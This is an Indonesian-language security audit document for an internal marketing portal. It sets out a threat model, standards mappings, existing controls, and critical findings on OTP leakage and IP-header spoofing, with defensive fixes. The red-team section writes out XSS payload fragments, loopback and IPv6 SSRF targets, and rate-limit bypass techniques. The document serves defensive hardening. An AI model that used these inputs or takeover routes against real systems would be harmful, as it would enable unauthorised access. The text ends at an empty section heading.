# SECURITY.md — Audit Keamanan Menyeluruh, Standar Industri & SOP Pertahanan (`Tekno AI Marketing` & Batas Root `teknotama.com`)

**Proyek:** Portal Internal `https://teknotama.com/marketing/` & Integrasi Lintas-Batas Root `https://teknotama.com/`  
**Organisasi:** PT Teknotama Prakarsa Mulia (`Magang-Teknotama`)  
**Versi Baseline yang Diaudit:** `v8.0` (Commit `66096b7`) → **Diperkeras pada `v8.1` (`2026-12-14`) & Diperluas dengan Kontrol Multi-Tenant / SEO CMS `v9.0` (`2026-12-25`, PHP `8.3.37` `ea-php83` di `/marketing/` & PHP `7.2.34`–`8.3.37` di Root `/public_html/`)**
**Tanggal Audit & Implementasi:** 14 Des 2026 (`v8.1`) & 25 Des 2026 (`v9.0`)
**Status Implementasi:** Seluruh kontrol **P0 + P1 + P2 (`SEC-01`–`SEC-20`)** serta addendum **`v9.0` (`SEC-V9-01`–`SEC-V9-07`)** selesai diimplementasikan dan terverifikasi otomatis (`test_v81_security.php` `87/87 PASS`, `test_v81_security_e2e.mjs` `36/36 PASS`, `test_v9_full.php` `77/77 PASS`, `test_v9_ui_e2e.mjs` `41/41 PASS`, `0` error/CSP violation).
**Klasifikasi Dokumen:** Internal Engineering & Security Governance (Diblokir HTTP `403` oleh `.htaccess` dan dikecualikan dari unggahan produksi)  
**Acuan Standar:** OWASP ASVS v5.0 (Target Level 2), OWASP Top 10:2025, OWASP WSTG v4.2, NIST SP 800-63B, & Mozilla HTTP Observatory

---

## Daftar Isi
1. [Ringkasan Eksekutif & Mengapa "Menyembunyikan URL" Tidak Cukup](#1-ringkasan-eksekutif--mengapa-menyembunyikan-url-tidak-cukup)
2. [Pemodelan Ancaman & Batas Kepercayaan (*Threat Model & Trust Boundaries*)](#2-pemodelan-ancaman--batas-kepercayaan-threat-model--trust-boundaries)
3. [Standar Emas Industri (*Industry Golden Standards*) & Cara Kerja Red Team](#3-standar-emas-industri-industry-golden-standards--cara-kerja-red-team)
4. [Inventaris Kontrol Keamanan Eksisting (`v8.0` Baseline)](#4-inventaris-kontrol-keamanan-eksisting-v80-baseline)
5. [Temuan Audit Kerentanan & Kelemahan (`SEC-01` s.d. `SEC-20`)](#5-temuan-audit-kerentanan--kelemahan-sec-01-sd-sec-20)
6. [Roadmap Hardening Cepat Pra-Tes Red Team (`v8.1 Security Hardening`)](#6-roadmap-hardening-cepat-pra-tes-red-team-v81-security-hardening)
7. [SOP Keamanan Operasional, Persiapan Tes Red Team & Tanggap Insiden](#7-sop-keamanan-operasional-persiapan-tes-red-team--tanggap-insiden)
8. [Addendum `v9.0` — Pemodelan Ancaman Multi-Tenant Label, Gudang SQLite & SEO CMS](#8-addendum-v90--pemodelan-ancaman-multi-tenant-label-gudang-sqlite--seo-cms-status-implemented--terverifikasi--25-des-2026)
9. [Addendum Pra-Implementasi `v9.1` — Jembatan Baca-Saja Lintas-Database (`TB-10`) & Guardrail Anti-Data-Leakage (`SEC-V91-01`..`05`)](#9-addendum-pra-implementasi-v91--jembatan-baca-saja-lintas-database-tb-10--guardrail-anti-data-leakage-sec-v91-01-sd-sec-v91-05)
10. [Addendum Pra-Implementasi `v10.0` — `TeknoAnalyticSystem` (`TAS`) Public Telemetry Ingestion (`TB-11`) & Kontrol `SEC-V10-01`..`06`](#10-addendum-pra-implementasi-v100--teknoanalyticsystem-tas-public-telemetry-ingestion-tb-11--kontrol-sec-v10-01-sd-sec-v10-06)

---

## 1. Ringkasan Eksekutif & Mengapa "Menyembunyikan URL" Tidak Cukup

### 1.1 Mengapa *Security by Obscurity* Langsung Terbuka di Menit Pertama Pentest
Menyembunyikan tautan `/marketing/` dari navbar publik `teknotama.com` berguna untuk mencegah klik tidak sengaja dari pengunjung umum, **tetapi sama sekali tidak menyembunyikan sistem dari penguji keamanan (Red Team / Pentester)** karena:
1. **Jejak di `robots.txt` Publik:** File publik `https://teknotama.com/robots.txt` secara eksplisit mencantumkan `Disallow: /marketing/data/`, `Disallow: /marketing/config/`, `Disallow: /marketing/includes/`, dan `Disallow: /marketing/gas/`. Dalam metodologi *Reconnaissance* (`OWASP WSTG-INFO-03`), file pertama yang dibaca setiap pentester adalah `robots.txt` — yang langsung mengonfirmasi keberadaan aplikasi di `/marketing/`.
2. **Kamus Pemindaian Direktori Standar:** Alat standar Red Team seperti `ffuf`, `gobuster`, `feroxbuster`, dan `dirsearch` menggunakan wordlist bawaan (`common.txt` / `raft-medium-directories.txt`) di mana kata `marketing`, `admin`, `login.php`, `api.php`, dan `cron.php` berada di 500 baris teratas (terdeteksi dalam `< 3 detik`).
3. **Berbagi Domain, File Rahasia, & Database dengan Web Publik:** `/marketing/` berjalan di origin yang sama (`https://teknotama.com`) dengan Company Profile, `/games/`, dan `/teknotools/`, membaca file kunci yang sama (`/public_html/teknotama_secrets.php`), serta menerima penulisan data langsung dari form survei publik `kontak.html` (`teknotama_api.php?action=booking` → `marketing/data/leads.json`).

### 1.2 Postur Keamanan Saat Ini (`v8.0`) dalam Angka
- **Fondasi Positif:** Sistem **bukan** aplikasi tanpa pengaman. Sebanyak **14 kontrol keamanan inti** sudah aktif (hashing password `BCRYPT`, token CSRF 256-bit dengan `hash_equals`, cookie `HttpOnly; SameSite=Strict` ber-path `/marketing/`, pencabutan sesi instan saat akun dinonaktifkan, isolasi `.htaccess` `403` berlapis, enkripsi `AES-256-GCM` pada password SMTP staf, validasi *magic-bytes* upload file, sanitasi formula CSV, perlindungan XXE, serta DNS-pinning dasar anti-SSRF pada crawler HTTP).
- **Celah yang Harus Ditutup Sebelum Tes Red Team:** Audit statis baris-demi-baris pada seluruh kode `/marketing/`, `gas/Code.gs`, dan jembatan root `teknotama_api.php` menemukan **20 temuan keamanan**:

| Tingkat Keparahan (*Severity*) | Jumlah | Dampak Utama Bila Diuji Red Team Saat Ini |
| :--- | :---: | :--- |
| **CRITICAL** | **2** | **(1)** Pengambilalihan akun `Admin IT` / `CEO` lewat kode OTP reset password yang dikirim plaintext ke grup Telegram bersama (`SEC-01`); **(2)** Brute-force tanpa batas & bypass 100% rate-limit via spoofing header `CF-Connecting-IP` pada `cms_admin_key` di root `teknotama_api.php` yang juga menjadi kunci master reset & enkripsi `/marketing/` (`SEC-02`). |
| **HIGH** | **6** | **(3)** *Authenticated SSRF* pemindaian port lokal cPanel/MySQL + *banner grabbing* + pencurian password SMTP tersimpan (`SEC-03`); **(4)** *Torn-read race condition* yang dapat mengosongkan (`wipe`) `users.json`/`leads.json` saat dihantam *scanner* paralel (`SEC-04`); **(5)** *Google Sheets Formula Injection* lintas-batas dari form publik + *fail-open* webhook GAS (`SEC-05`); **(6)** Sesi curian tetap aktif pasca reset password & `auto_tick` menggagalkan idle timeout selamanya (`SEC-06`); **(7)** Absennya header `CSP`/`HSTS`/`X-Frame-Options: DENY` & script CDN `lucide@latest` tanpa SRI yang pasti ditandai merah oleh scanner otomatis (`SEC-07`); **(8)** 5 API key/token tersimpan plaintext di `integrations.json` (`SEC-08`). |
| **MEDIUM** | **7** | Bypass SSRF IPv6 hex/NAT64 & ketiadaan `CURL_IPRESOLVE_V4` (`SEC-09`), PDF `inline` & iframe tanpa `CSP: sandbox` (`SEC-10`), celah rate-limit/kuota `lead_send_email` & bug lockout Wi-Fi kantor (`SEC-11`), *user/timing enumeration* & bocornya versi PHP di `?action=health` (`SEC-12`), CRLF subject/header mail di root PHP 7.2 (`SEC-13`), granularitas RBAC konfigurasi bersama (`SEC-14`), serta *indirect prompt injection* & masking NIK/NPWP (`SEC-15`). |
| **LOW / Hardening** | **5** | Perluasan blokir dotfile/backup di `marketing/.htaccess` & HTTPS mandiri (`SEC-16`), kebijakan kompleksitas & throttle per-akun login (`SEC-17`), forensik IP/alert keamanan di `system_logs.json` (`SEC-18`), *garbage collection* file sesi kustom (`SEC-19`), dan hardening non-eksekusi folder `uploads/` (`SEC-20`). |

> **Pembaruan Status (`v8.1` — 14 Des 2026):** Seluruh 20 temuan di atas (`P0 + P1 + P2`) **telah diimplementasikan dan diverifikasi** melalui suite regresi keamanan lokal (`test_v81_security.php`: `87/87 PASS`) serta uji *headless Chrome* (`test_v81_security_e2e.mjs`: `36/36 PASS`, `0` pelanggaran CSP, `0` permintaan CDN `cdn.tailwindcss.com`/`unpkg.com`, `0px` horizontal overflow). Pasca-deploy FTPS, admin cukup memastikan re-deploy `gas/Code.gs` (dengan `SHARED_SECRET`) di Apps Script dan opsional menambahkan `marketing_recovery_key` terpisah di `teknotama_secrets.php`.

---

## 2. Pemodelan Ancaman & Batas Kepercayaan (*Threat Model & Trust Boundaries*)

### 2.1 Aset Kritis yang Dilindungi (*Crown Jewels*)
1. **Kredensial & Kunci Kriptografi:** `teknotama_secrets.php` (API key LLM & `cms_admin_key`), hash password anggota (`users.json`), App Password SMTP pribadi/kantor staf (`smtp_pass_enc`), serta token integrasi (`telegram_bot_token`, `gas_shared_secret`, `tavily_api_key`, `serper_api_key`, `cron_secret`).
2. **Data Komersial & Rahasia Dagang B2B:** Daftar klien aktif & nilai penawaran (`leads.json`), daftar harga modal/margin internal (`pricing.json`), serta dokumen foto proyek & PDF **BAST** penagihan resmi (`data/uploads/`).
3. **Reputasi Domain & Infrastruktur Server:** Reputasi pengiriman email `@teknotama.com` (mencegah penyalahgunaan portal menjadi *spam relay*), ketersediaan akun shared hosting cPanel (`baciro.idweb.host`), dan integritas Google Sheets manajemen.

### 2.2 Peta 6 Batas Kepercayaan (*Trust Boundaries*)

```
[Internet Publik / Red Team Scanner]
   │
   ├──► (TB-1) Root Publik teknotama.com (Berisiko revert cPanel ke PHP 7.2.34!)
   │       │    • kontak.html / admin-testimoni.html ──► teknotama_api.php
   │       │
   │       ├──► (TB-2) Jembatan File Bersama (Cross-Zone Shared State)
   │       │            • Baca bersama : /public_html/teknotama_secrets.php (cms_admin_key!)
   │       │            • Tulis silang : /public_html/marketing/data/leads.json
   │       │
   ├──► (TB-3) Sub-Portal Satu Origin (https://teknotama.com/{games,teknotools,...})
   │            • Berbagi origin skema+host yang sama di browser (relevan untuk Cookie Path, XFO/CSP)
   │
   └──► (TB-4) Perimeter Portal Internal /marketing/ (Terkunci PHP 8.3.37 ea-php83)
           │    • login.php / logout.php / index.php / api.php / cron.php
           │    • 4-Tier RBAC: Marketing (staff) -> Ketua Marketing (manager) -> CEO -> Admin IT
           │
           ├──► (TB-5) Koneksi Outbound Server-ke-Internet / Socket Mentah
           │            • HTTP/RSS Crawler (cURL) ke website target & portal berita eksternal
           │            • Raw Socket TCP/TLS (stream_socket_client) ke server SMTP kustom
           │
           └──► (TB-6) API Eksternal Pihak Ketiga
                        • Groq / Gemini / OpenRouter (LLM Free-Tier — wajib PII Masking)
                        • Tavily / Serper Search API
                        • Telegram Bot API & Google Apps Script Webhook (Code.gs -> Google Sheets)
```

---

## 3. Standar Emas Industri (*Industry Golden Standards*) & Cara Kerja Red Team

Dalam industri keamanan siber modern, pengujian aplikasi web B2B/CRM internal dinilai terhadap **4 kerangka standar utama**:

### 3.1 OWASP ASVS v5.0 — Target Kepatuhan: **Level 2 (*Standard*)**
*OWASP Application Security Verification Standard (ASVS) v5.0* membagi kematangan keamanan aplikasi ke 3 level:
- *Level 1 (Opportunistic):* Hanya untuk website publik statis/risiko rendah.
- **Level 2 (*Standard* — Golden Standard Industri untuk Aplikasi Bisnis & CRM B2B):** Wajib untuk sistem yang memproses data pelanggan (PII), dokumen kontrak/BAST, komunikasi bisnis, dan hak akses multi-peran.
- *Level 3 (Advanced):* Untuk sistem perbankan inti, militer, atau infrastruktur medis kritis.

**Target Tekno AI Marketing adalah memenuhi kontrol kunci OWASP ASVS Level 2** pada area berikut:

| Area Kontrol ASVS | Persyaratan *Golden Standard* Industri | Target Standar di `Tekno AI Marketing` |
| :--- | :--- | :--- |
| **Autentikasi & Pemulihan (`V2` / `V6`)** | Password di-hash algoritma adaptif (`bcrypt`/`Argon2`), tahan enumerasi waktu/pesan, throttle per-IP & per-akun, OTP *out-of-band* CSPRNG berumur pendek hanya dikirim ke kanal pribadi pemilik akun. | `PASSWORD_BCRYPT`, *dummy-hash constant-time verify*, OTP hanya ke email pribadi terverifikasi (0 kode OTP di grup Telegram), pemisahan kunci CMS publik dari kunci pemulihan admin. |
| **Manajemen Sesi (`V3` / `V7`)** | ID sesi CSPRNG, rotasi ID saat login & perubahan privilese/password, cookie `Secure; HttpOnly; SameSite=Strict`, *idle timeout* **dan** *absolute timeout*, pencabutan seluruh sesi saat ganti/reset password. | Cookie `TKT_MKT_SESS` terisolasi `path=/marketing/`, invalidasi otomatis via timestamp `password_updated_at > login_at`, `auto_tick` tidak mereset idle timer, + batas sesi absolut 16 jam. |
| **Kontrol Akses (`V4` / `V8`)** | Penegakan RBAC *deny-by-default* di sisi server pada setiap endpoint API (tidak mengandalkan penyembunyian tombol UI). | Guard server-side eksplisit untuk `staff`, `supervisor` (`manager`/`ceo`/`admin`), `privileged` (`ceo`/`admin`), dan `admin_only` (`admin`) di seluruh aksi `api.php`. |
| **Validasi, Sanitasi & Anti-Injeksi (`V5`)** | Output encoding kontekstual (HTML/JS/CSV/Sheets/SMTP), penolakan CRLF pada header/envelope email, pembatasan ukuran request body, pembatas data tak tepercaya pada LLM. | `escapeHtml` + CSP ketat, sanitasi formula baik di CSV maupun payload Google Sheets (`Code.gs`), sanitasi ketat RFC 5321 envelope SMTP, batas body JSON `512 KB`. |
| **Kriptografi & Rahasia (`V6` / `V11`)** | Seluruh kredensial/API key pihak ketiga di penyimpanan aplikasi wajib terenkripsi *authenticated encryption* (`AES-256-GCM`) dengan kunci 256-bit terpisah dari password aplikasi lain. | Kunci enkripsi khusus 256-bit (`data/.app_key` + backup secret), enkripsi `AES-256-GCM` penuh untuk `smtp_pass_enc` **dan** seluruh secret di `integrations.json`. |
| **Konkurensi & Ketahanan Data (`V11` / `V15`)** | Operasi baca-ubah-tulis bebas *race condition*, *torn read*, dan korupsi data di bawah beban paralel tinggi. | Penulisan file atomik (`tempnam` + `rename` POSIX) + kunci transaksi eksklusif `flock(LOCK_EX)` pada setiap siklus *read-modify-write*. |
| **Keamanan File & Dokumen (`V12`)** | Validasi tipe konten nyata (*magic bytes*), nama file acak di luar akses langsung web, batas ukuran, serta isolasi eksekusi (`CSP: sandbox`) saat menyajikan dokumen aktif seperti PDF. | `finfo` + `getimagesize` + `.htaccess` `Require all denied` & non-eksekusi di `data/uploads/`, streaming `doc_view` dengan header `Content-Security-Policy: default-src 'none'; sandbox`. |
| **Proteksi SSRF & Koneksi Keluar (`V13`)** | Validasi allowlist skema & port, resolusi & verifikasi biner IPv4/IPv6 publik, DNS pinning anti-rebinding pada **semua** klien jaringan (baik HTTP cURL maupun socket SMTP/Webhook). | Validasi biner `inet_pton` (blokir IPv4/IPv6 privat, loopback, link-local, CGNAT, NAT64, metadata), `CURL_IPRESOLVE_V4` + `CURLOPT_RESOLVE`, serta pembatasan SMTP hanya ke host publik port `465`/`587` wajib TLS. |
| **Konfigurasi HTTP & Rantai Pasok (`V14`)** | Header keamanan lengkap (`CSP`, `HSTS`, `X-Content-Type-Options`, `X-Frame-Options: DENY`, `Referrer-Policy`, `Permissions-Policy`, `COOP`/`CORP`), tanpa ketergantungan script `@latest` tanpa SRI, tanpa bocoran versi server/PHP. | Tailwind CSS terkompilasi lokal + Lucide lokal/pinned-SRI, skor target **Mozilla Observatory `A` / `A+`**, respons `health` publik minimalis tanpa versi PHP. |
| **Logging Keamanan & Deteksi (`V16`)** | Pencatatan event autentikasi, perubahan hak akses, kegagalan akses/input mencurigakan lengkap dengan waktu, aktor, & IP sumber tanpa membocorkan password/token ke log. | `system_logs.json` mencatat `ip` & kategori `SECURITY`, alert otomatis ber-throttle saat terdeteksi brute-force atau percobaan SSRF. |

### 3.2 Pemetaan ke OWASP Top 10:2025 & NIST SP 800-63B
- **OWASP Top 10 (Edisi 2025):** Mencakup `A01:2025 Broken Access Control` (kini menggabungkan SSRF), `A02:2025 Security Misconfiguration` (headers, `.htaccess`, info leak), `A03:2025 Software Supply Chain Failures` (CDN `@latest` tanpa SRI), `A04:2025 Cryptographic Failures` (plaintext secrets & SMTP non-TLS), `A05:2025 Injection` (XSS, CRLF mail, CSV/Sheets formula injection), `A06:2025 Insecure Design` (kuota & prompt boundary), `A07:2025 Authentication Failures` (OTP leak, brute-force, session invalidation), `A08:2025 Software or Data Integrity Failures`, `A09:2025 Security Logging and Alerting Failures`, dan **`A10:2025 Mishandling of Exceptional Conditions`** (kategori baru 2025 yang menyoroti *race conditions* / *fail-open* saat beban ekstrem).
- **NIST SP 800-63B:** Melarang pembatasan pemotongan password diam-diam tanpa batas wajar (wajib dukung s.d. `64–128` karakter), mewajibkan perbandingan waktu-konstan pada verifikasi rahasia, mewajibkan pengiriman *out-of-band* OTP hanya ke saluran milik subjek yang terverifikasi, serta mewajibkan rotasi dan pencabutan sesi saat kredensial berubah.

### 3.3 Apa yang Akan Dilakukan Tim Siber Red Team Saat Menguji Sistem Anda (`OWASP WSTG`)
Berdasarkan *OWASP Web Security Testing Guide (WSTG v4.2)*, berikut urutan serangan yang hampir pasti dijalankan penguji Red Team:
1. **Menit 0–15 (*Passive & Active Recon* — `WSTG-INFO` & `WSTG-CONF`):** Membaca `robots.txt`, `sitemap.xml`, header HTTP (`curl -I`), mencari kebocoran `.git`, `.env`, `*.md`, `*.json`, `*.bak`, memeriksa endpoint `?action=health`, serta menjalankan *automated scanner* (`Nuclei`, `OWASP ZAP`, `Burp Suite Pro`, `Mozilla Observatory`).
2. **Menit 15–45 (*Authentication, OTP & Rate-Limit Testing* — `WSTG-ATHN`):** Menguji enumerasi username/email di `login.php` & `Lupa Password`, mengirim *burst* `50–200` request paralel dengan header spoofing `X-Forwarded-For` / `CF-Connecting-IP` untuk menjebol rate-limit login, OTP, dan `cms_admin_key`. **(Efek samping kritis: burst paralel ini juga akan memicu *race condition* `SEC-04` jika penulisan JSON belum atomik!)**
3. **Menit 45–75 (*Session, CSRF & RBAC Authorization* — `WSTG-SESS` & `WSTG-ATHZ`):** Menguji apakah tombol `Keluar` + tombol *Back* browser benar-benar mematikan sesi, apakah sesi lama mati setelah ganti password, apakah request tanpa token CSRF ditolak `403`, dan apakah akun level rendah (`Marketing`) bisa memanggil aksi `Admin IT` / `CEO` (`integrations_save`, `user_save`, `trash_purge`, `pricing_save`, `logs`).
4. **Menit 75–120 (*Input Validation, XSS, File Upload, & SSRF* — `WSTG-INPV` & `WSTG-BUSL`):** Menyuntikkan payload XSS (`<img src=x onerror=...>`, `javascript:...`) ke semua kolom form (termasuk dari form publik `kontak.html` agar tereksekusi di layar Admin — *Blind XSS*!), mengunggah file *polyglot* PHP-dalam-JPG atau PDF berisi JavaScript ke modul BAST, serta memasukkan URL internal (`http://127.0.0.1:2082`, `http://[::ffff:7f00:1]/`, atau `smtp_host = 127.0.0.1`) ke fitur Riset Website, RSS, Webhook, dan Pengaturan SMTP.

---

## 4. Inventaris Kontrol Keamanan Eksisting (`v8.0` Baseline)

Sebelum membahas celah yang ditemukan, tabel berikut mendokumentasikan **14 kontrol keamanan yang sudah dibangun dan berfungsi baik** pada baseline `v8.0`:

| No | Domain Keamanan | Implementasi Aktif Saat Ini | Referensi Kode |
| :-: | :--- | :--- | :--- |
| 1 | **Guard Eksekusi Langsung Include** | Seluruh file di `marketing/includes/*.php` memeriksa konstanta `TEKNOTAMA_MARKETING_INTERNAL` dan langsung menghentikan eksekusi dengan `HTTP 403 Forbidden` bila diakses langsung. | `includes/*.php:6–9` |
| 2 | **Penekanan Bocoran Error PHP** | `error_reporting(0)` dan `ini_set('display_errors', '0')` aktif sejak bootstrap sehingga *stack trace* atau path absolut server cPanel tidak bocor ke layar. | `includes/bootstrap.php:7–8` |
| 3 | **Isolasi Web Server Berlapis (`.htaccess`)** | `Options -Indexes` mematikan directory listing; `marketing/.htaccess` memblokir `config/`, `data/`, `includes/`, `gas/` (`RewriteRule ... [F,L]`) serta file `.md`, `.json`, `.log`, `.gs`; diperkuat lagi dengan `.htaccess` `Require all denied` di masing-masing subfolder termasuk `data/sessions/`, `data/uploads/`, dan `data/ratelimit/`. | `marketing/.htaccess:4–25`, `config/.htaccess`, `includes/.htaccess`, `gas/.htaccess` |
| 4 | **Penguncian Runtime PHP 8.3 & No-Index** | `marketing/.htaccess` mengunci `ea-php83` secara independen (kebal terhadap revert `ea-php72` di root) dan memaksa `X-Robots-Tag: noindex, nofollow, noarchive` + `<meta name="robots">` + `marketing/robots.txt`. | `marketing/.htaccess:6–33`, `index.php:7`, `login.php:129` |
| 5 | **Hashing Password Kuat (`BCRYPT`)** | Seluruh password akun di-hash menggunakan `password_hash(..., PASSWORD_BCRYPT)` dan diverifikasi dengan `password_verify()`. Hash tidak pernah dikirim ke respons API maupun disimpan di `$_SESSION`. | `includes/auth.php:137–156, 353`, `api.php:2464` |
| 6 | **Perbandingan Kriptografis Waktu-Konstan** | Verifikasi token CSRF, hash OTP reset password, `cms_admin_key`, dan `cron_secret` sudah menggunakan `hash_equals()` untuk mencegah *byte-by-byte timing attack*. | `includes/auth.php:111, 484, 597, 639`, `cron.php:21` |
| 7 | **Proteksi CSRF Menyeluruh pada Mutasi** | Token CSPRNG 256-bit (`random_bytes(32)`) diverifikasi wajib pada semua endpoint `POST` di `api.php` (header `X-CSRF-Token` maupun multipart `_csrf`), form `login.php`, serta `logout.php`, dan dirotasi saat login berhasil. | `includes/auth.php:100–124, 369`, `logout.php:8–15` |
| 8 | **Hardening Cookie Sesi & Pencabutan Instan** | Cookie sesi khusus `TKT_MKT_SESS` dikunci ke `path=/marketing/` (terisolasi dari `/` dan `/games/`), `HttpOnly`, `SameSite=Strict`, `session.use_strict_mode=1`, `session_regenerate_id(true)` saat login, folder sesi privat `0700`, serta reload `users.json` di setiap request sehingga akun yang dinonaktifkan terputus detik itu juga. | `includes/auth.php:15–96, 368` |
| 9 | **Anti-Spoofing IP di `/marketing/` & Guard Dev** | `tkt_mkt_get_client_ip()` di `/marketing/` **hanya** membaca `$_SERVER['REMOTE_ADDR']` (mengabaikan `X-Forwarded-For`), dan `tkt_mkt_is_local_dev()` mewajibkan kecocokan ganda `HTTP_HOST` **dan** `REMOTE_ADDR` loopback. | `includes/bootstrap.php:23–38, 282–287` |
| 10 | **Enkripsi Terautentikasi `AES-256-GCM`** | Password SMTP staf dienkripsi dengan `AES-256-GCM` menggunakan IV acak 96-bit (`random_bytes(12)`) dan *authentication tag* 128-bit, serta hanya mengembalikan boolean `has_smtp_password` ke frontend. | `includes/bootstrap.php:211–268`, `includes/auth.php:137–156` |
| 11 | **Validasi Upload File & Streaming Terautentikasi** | Upload BAST memvalidasi ukuran per-jenis file, memeriksa MIME nyata via `finfo_file()` + fallback *magic bytes* + `getimagesize()`, menghasilkan nama file acak di server (`DOC-...`), menolak path traversal via `basename()` + regex `lead_id`, dan menyajikannya hanya lewat `GET ?action=doc_view` terautentikasi dengan `X-Content-Type-Options: nosniff`. | `includes/projects.php:250–448` |
| 12 | **Proteksi XSS Konsisten & Anti-Tabnabbing** | Seluruh data dinamis di `app.js` melewati `escapeHtml()`, `renderSafeMarkdown()` melakukan *HTML-escape terlebih dahulu* sebelum memformat teks tebal/list, URL tautan disaring `safeHttpUrl()` (`^https?://`), dan semua tautan `target="_blank"` disertai `rel="noopener noreferrer"`. | `assets/app.js:97–183`, `index.php`, `login.php` |
| 13 | **Proteksi CSV Formula Injection** | `tkt_mkt_csv_safe_cell()` menambahkan prefix `'` pada sel yang diawali `=`, `+`, `-`, `@`, `\t`, atau `\r` sehingga file ekspor Excel aman dari eksekusi makro/DDE. | `includes/bootstrap.php:399–410`, `api.php:2865` |
| 14 | **Proteksi Dasar SSRF HTTP Crawler & Anti-XXE** | Crawler riset & RSS membatasi skema `http`/`https` port `80`/`443`, menolak kredensial URL, memblokir domain internal, mem-pin DNS via `CURLOPT_RESOLVE` dengan `CURLOPT_FOLLOWLOCATION => false` (re-validasi manual maks 2 hop), membatasi ukuran baca stream, serta mematikan entitas eksternal XML (`LIBXML_NONET`). | `includes/researcher.php:35–212, 1105–1215` |

---

## 5. Temuan Audit Kerentanan & Kelemahan (`SEC-01` s.d. `SEC-20`)

Berikut daftar lengkap 20 celah keamanan yang ditemukan dari audit statis menyeluruh, diurutkan berdasarkan tingkat keparahan dan dampak nyatanya dalam pengujian Red Team:

---

### 5.1 Temuan Tingkat `CRITICAL`

#### `SEC-01` — Broadcast Plaintext Kode OTP Reset Password Semua Akun (Termasuk `Admin IT` & `CEO`) ke Grup Telegram Bersama
- **Severity:** **CRITICAL** (Estimasi CVSS v3.1: **9.1** — `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L`)
- **Pemetaan Standar:** `OWASP A07:2025 Authentication Failures` | `ASVS V6.3 / NIST SP 800-63B §5.1.3` | `CWE-287` & `CWE-200`
- **Lokasi Kode:** `marketing/includes/auth.php` baris `551–554` dan `571–577`
- **Analisis Teknis & Skenario Red Team:**
  Pada `tkt_mkt_request_password_reset_otp()`:
  1. Baris `571–577`: Meskipun akun target (misalnya `@farrel` dengan peran `Admin IT` atau `@pakbram` dengan peran `CEO`) sudah mendaftarkan email pemulihan pribadi, fungsi ini **selalu mengirimkan kode OTP plaintext 8 karakter yang sama ke `telegram_chat_id` grup tim bersama** apabila integrasi Telegram aktif.
  2. Baris `551–554`: Apabila suatu akun belum mengisi kolom `email` pribadi, sistem bukannya menolak permintaan OTP, melainkan **mengirimkan kode OTP akun tersebut ke `alert_email_to` bersama** (`admin@teknotama.com`).
  - *Dampak:* Siapa pun anggota tim/eks-anggota/bot di grup Telegram notifikasi (atau pemegang inbox email umum) dapat membuka halaman publik `login.php?mode=forgot`, mengetik `farrel` atau `pakbram`, membaca kode OTP yang muncul di grup Telegram, dan mengambil alih akun tertinggi dalam `< 30 detik` (*Full Privilege Escalation / Account Takeover*).
- **Rancangan Perbaikan Defensif (P0):**
  1. **Hapus total pengiriman kode OTP ke Telegram.** Kanal Telegram maksimal hanya boleh menerima *notifikasi peringatan keamanan tanpa kode* (contoh: `"[SECURITY] Permintaan OTP reset password untuk @farrel dari IP 203.0.113.5"`).
  2. **Tolak *fail-closed* bila akun belum memiliki email pribadi:** Jika `$userEmail === ''`, jangan pernah fallback ke `alert_email_to`; kembalikan respons generik dan arahkan pengguna meminta reset melalui Admin/CEO.

---

#### `SEC-02` — Brute-Force Tanpa Batas & Bypass 100% Rate-Limit via Spoofing `CF-Connecting-IP` pada `cms_admin_key` Lintas-Portal
- **Severity:** **CRITICAL** (Estimasi CVSS v3.1: **8.8** — `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L`)
- **Pemetaan Standar:** `OWASP A07:2025 Authentication Failures` & `A04:2025 Cryptographic Failures` | `ASVS V6.2 / V11.3` | `CWE-307`, `CWE-290`, & `CWE-522`
- **Lokasi Kode:** Root `teknotama_api.php` baris `148–154` (`teknotama_get_client_ip`) & `1336–1347` (`teknotama_handle_testimonials_delete`); dampak silang ke `marketing/includes/auth.php:484` & `marketing/includes/bootstrap.php:208`
- **Analisis Teknis & Skenario Red Team:**
  1. **Satu Kunci untuk Tiga Fungsi Kritis (*Key Reuse Across Trust Boundaries*):** Nilai `cms_admin_key` di `teknotama_secrets.php` dipakai sekaligus untuk: (a) mengelola testimoni di halaman publik `admin-testimoni.html`, (b) **mereset password akun siapa pun (termasuk `Admin IT`) tanpa OTP** di `marketing/login.php?mode=forgot&tab=key`, dan (c) **menurunkan kunci enkripsi `AES-256-GCM`** di `/marketing/` (`tkt_mkt_get_encryption_key()`).
  2. **Zero Rate-Limit di Root:** Handler publik `POST /teknotama_api.php?action=testimonials_delete` (`baris 1336–1347`) memeriksa `hash_equals($configuredAdminKey, $adminKey)` **tanpa pemanggilan `teknotama_check_rate_limit()` sama sekali**!
  3. **100% Rate-Limit Bypass via Header Spoofing di Root:** Fungsi `teknotama_get_client_ip()` (`teknotama_api.php:150`) memercayai header `HTTP_CF_RAY` + `HTTP_CF_CONNECTING_IP` dari request klien tanpa memverifikasi apakah koneksi TCP (`REMOTE_ADDR`) benar-benar berasal dari rentang IP resmi Cloudflare (padahal server `baciro.idweb.host` diakses langsung di LiteSpeed!). Pentester cukup menambahkan header palsu `CF-Ray: 123` dan merotasi `CF-Connecting-IP: 1.2.3.X` pada setiap request untuk mem-bypass **seluruh** rate-limit di `teknotama_api.php` (termasuk `testimonials_save`, banjir ribuan lead palsu & spam email di `?action=booking`, serta pengurasan kuota AI di `?action=chat`).
- **Rancangan Perbaikan Defensif (P0):**
  1. Di `teknotama_api.php`, ubah `teknotama_get_client_ip()` agar **hanya menggunakan `$_SERVER['REMOTE_ADDR']`** (konsisten dengan `marketing/includes/bootstrap.php`), serta tambahkan rate-limit ketat ber-`flock` (`5 percobaan gagal / 15 menit`) pada `testimonials_delete` dan `testimonials_save` (hitung hanya saat kunci salah, atau batasi ketat per IP).
  2. **Pemisahan Kunci (*Cryptographic Key Separation*) di `/marketing/`:**
     - Gunakan kunci acak 256-bit independen di `marketing/data/.app_key` (dibangkitkan otomatis `bin2hex(random_bytes(32))`, serupa dengan arsitektur `teknotools/data/.app_key`, dengan migrasi transparan untuk data lama yang masih terenkripsi kunci turunan `cms_admin_key`) untuk enkripsi `AES-256-GCM`.
     - Gunakan field kunci pemulihan terpisah (`marketing_recovery_key` di `portal_config.php` / `teknotama_secrets.php`), atau hanya izinkan `cms_admin_key` untuk `setup` awal saat `users.json` masih kosong (dan wajibkan kunci khusus `marketing_recovery_key` setelah portal aktif) sehingga bocornya kunci CMS Testimoni **tidak pernah** dapat mengambil alih `/marketing/`!

---

### 5.2 Temuan Tingkat `HIGH`

